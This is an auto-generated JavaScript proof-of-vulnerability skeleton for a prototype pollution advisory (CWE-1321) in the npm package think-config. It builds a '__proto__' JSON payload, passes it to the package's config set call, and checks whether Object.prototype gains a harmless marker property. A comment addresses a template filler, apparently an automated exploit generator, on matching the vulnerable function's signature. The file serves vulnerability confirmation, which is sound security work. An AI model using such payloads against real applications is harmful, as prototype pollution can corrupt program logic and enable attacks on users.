// Auto-generated PoV skeleton for disp_GHSA-6cj2-92m5-7mvp (CWE-1321)
// Package: think-config
// Vulnerability: CWE-1321 Prototype Pollution — missing guard on key '__proto__'
// 
const target = require('think-config');

// _payload is pre-built for the '__proto__' attack vector.
// JSON.parse forces __proto__ to stay as an own property
const _target = {};
const _payload = JSON.parse('{"__proto__": {"_dt_293d5947": true}}') ;

// {{TRIGGER_CALL}}: replace this comment with the statement(s) that invoke the
// package's REAL vulnerable API so that Object.prototype['_dt_293d5947'] becomes true.
// Use the exact export name and FULL call signature of the vulnerable function shown
// in the patch context above. Do NOT assume a 2-argument shallow call: many merge /
// assign / unflatten utilities only reach the nested object in a recursive ("deep")
// mode, which can require an extra argument or a specific argument order/form. Match
// the function's actual signature rather than a generic (_target, _payload) guess.
// DO NOT change _payload or the if() check below.
try {
  const cfg = new target();
  cfg.set('__proto__', _payload.__proto__);
} catch (e) {}

if (({})._dt_293d5947 === true) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}